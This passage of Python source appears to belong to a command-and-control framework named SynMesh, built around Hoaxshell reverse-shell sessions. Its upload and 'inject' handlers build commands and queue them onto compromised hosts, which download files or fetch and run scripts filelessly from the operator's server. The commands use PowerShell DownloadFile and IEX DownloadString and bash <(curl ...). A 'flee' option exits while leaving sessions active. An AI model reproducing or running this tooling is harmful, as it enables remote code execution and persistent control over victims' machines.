                identity = f"{CoreServer.server_id}:{core_settings.bind_port}:{CoreServer.hostname}"
                sock.sendall(struct.pack('>I', len(identity)) + identity.encode())
                
                # Receive sibling ID
                response = self.core._recv_msg(sock)
                if response:
                    parts = response.decode().split(':')
                    if len(parts) >= 2 and is_valid_uuid(parts[0]):
                        sibling_id = parts[0]
                        hostname = parts[1]
                        CoreServer.sibling_servers[sibling_id] = {
                            'Hostname': hostname,
                            'Server IP': ip,
                            'Server Port': port,
                            'Status': 'Active'
                        }
                        print(f"{Colors.GREEN}Connected to sibling: {hostname} ({ip}:{port}){Colors.END}")
                    else:
                        print(f"{Colors.RED}Connection failed: Invalid response.{Colors.END}")
                else:
                    print(f"{Colors.RED}Connection failed: No response.{Colors.END}")
            elif response == CoreServer.CONNECT_DENY:
                print(f"{Colors.RED}Connection denied.{Colors.END}")
            else:
                print(f"{Colors.RED}Connection failed.{Colors.END}")
            
            sock.close()
        except socket.timeout:
            print(f"{Colors.RED}Connection timed out.{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}Connection failed: {e}{Colors.END}")
    
    def _handle_upload(self, args: List[str]):
        """Handle upload command"""
        if len(args) < 3:
            print(f"{Colors.RED}Usage: upload <LOCAL_FILE> <REMOTE_PATH> <SESSION_ID>{Colors.END}")
            return
        
        local_file = args[0]
        remote_path = args[1]
        session_id = SessionManager.get_session_id(args[2])
        
        if not session_id:
            print(f"{Colors.RED}Session not found.{Colors.END}")
            return
        
        if not os.path.isfile(local_file):
            print(f"{Colors.RED}File not found: {local_file}{Colors.END}")
            return
        
        # Read file
        try:
            with open(local_file, 'rb') as f:
                file_data = f.read()
        except Exception as e:
            print(f"{Colors.RED}Failed to read file: {e}{Colors.END}")
            return
        
        # Generate ticket
        ticket = uuid4().hex
        FileSmuggler.file_transfer_tickets[ticket] = {
            'data': file_data,
            'issuer': 'self',
            'lifespan': 1,
            'reset_prompt': False
        }
        
        # Construct upload command
        ip = SessionManager.active_sessions[session_id].get('iface', '127.0.0.1')
        port = file_settings.bind_port
        shell_type = SessionManager.active_sessions[session_id].get('Shell', 'unix')
        
        if shell_type == 'powershell.exe':
            cmd = f"(New-Object Net.WebClient).DownloadFile('http://{ip}:{port}/{ticket}', '{remote_path}')"
        elif shell_type == 'cmd.exe':
            cmd = f'powershell -c "(New-Object Net.WebClient).DownloadFile(\\"http://{ip}:{port}/{ticket}\\", \\"{remote_path}\\")"'
        else:
            cmd = f'curl -s http://{ip}:{port}/{ticket} -o {remote_path} || wget -q http://{ip}:{port}/{ticket} -O {remote_path}'
        
        # Execute
        Hoaxshell.command_pool[session_id].append({'data': cmd, 'issuer': 'self', 'quiet': False})
        print(f"{Colors.GREEN}Upload initiated.{Colors.END}")
    
    def _handle_inject(self, args: List[str]):
        """Handle inject command (fileless execution)"""
        if not args:
            print(f"{Colors.RED}Usage: inject <LOCAL_FILE>{Colors.END}")
            return
        
        local_file = args[0]
        
        if not os.path.isfile(local_file):
            print(f"{Colors.RED}File not found: {local_file}{Colors.END}")
            return
        
        # Read file
        try:
            with open(local_file, 'r') as f:
                script_data = f.read()
        except Exception as e:
            print(f"{Colors.RED}Failed to read file: {e}{Colors.END}")
            return
        
        if not script_data.strip():
            print(f"{Colors.RED}File is empty.{Colors.END}")
            return
        
        # Execute in active shell
        if Hoaxshell.active_shell:
            session_id = Hoaxshell.active_shell
            shell_type = SessionManager.active_sessions[session_id].get('Shell', 'unix')
            
            if shell_type not in ['powershell.exe', 'unix', 'zsh', 'cmd.exe']:
                print(f"{Colors.RED}Shell type not supported for injection.{Colors.END}")
                return
            
            # Generate ticket
            ticket = uuid4().hex
            ip = SessionManager.active_sessions[session_id].get('iface', '127.0.0.1')
            port = file_settings.bind_port
            
            FileSmuggler.file_transfer_tickets[ticket] = {
                'data': script_data,
                'issuer': 'self',
                'lifespan': 1,
                'reset_prompt': False
            }
            
            # Construct injection command
            if shell_type == 'powershell.exe':
                cmd = f"IEX (New-Object Net.WebClient).DownloadString('http://{ip}:{port}/{ticket}')"
            elif shell_type in ['unix', 'zsh']:
                cmd = f"bash <(curl -s http://{ip}:{port}/{ticket}) || bash <(wget -q -O- http://{ip}:{port}/{ticket})"
            else:
                print(f"{Colors.RED}Unsupported shell for injection.{Colors.END}")
                return
            
            Hoaxshell.command_pool[session_id].append({'data': cmd, 'issuer': 'self', 'quiet': False})
            print(f"{Colors.GREEN}Injection initiated.{Colors.END}")
        else:
            print(f"{Colors.RED}No active shell session. Use 'shell <SESSION_ID>' first.{Colors.END}")
    
    def _exit(self):
        """Exit the application"""
        if SessionManager.active_sessions:
            print(f"{Colors.YELLOW}Terminating active sessions...{Colors.END}")
            for sid in list(SessionManager.active_sessions.keys()):
                if SessionManager.active_sessions[sid].get('self_owned', False):
                    SessionManager.kill_session(sid)
        
        self.running = False
        print(f"\n{Colors.GREEN}Goodbye!{Colors.END}")
        sys.exit(0)
    
    def _flee(self):
        """Exit without terminating sessions"""
        self.running = False
        print(f"\n{Colors.GREEN}Fleeing... Sessions remain active.{Colors.END}")
        print(f"{Colors.DIM}Use 'connect' to reconnect later.{Colors.END}")
        sys.exit(0)

# =============================================================================
# Main Entry Point
# =============================================================================

def main():
    """Main entry point for SynMesh"""
    try:
        # Check dependencies
        try:
            import netifaces
            import Cryptodome
            import readline
        except ImportError as e:
            print(f"{Colors.RED}Missing dependency: {e}{Colors.END}")
            print(f"{Colors.DIM}Install required packages: pip install netifaces pycryptodome{Colors.END}")
            sys.exit(1)
        
        # Check network
        interfaces = NetworkInterfaceManager.get_all_interfaces()
        if not interfaces:
            print(f"{Colors.RED}No network interfaces found!{Colors.END}")
            print(f"{Colors.DIM}Make sure you have network connectivity.{Colors.END}")
            sys.exit(1)
        
        # Start application
        app = SynMesh()
        app.start()
        
    except KeyboardInterrupt:
        print(f"\n{Colors.GREEN}Exiting...{Colors.END}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Colors.RED}Fatal error: {e}{Colors.END}")
        import traceback
        traceback.print_exc()
        sys.exit(1)

if __name__ == '__main__':
    main()
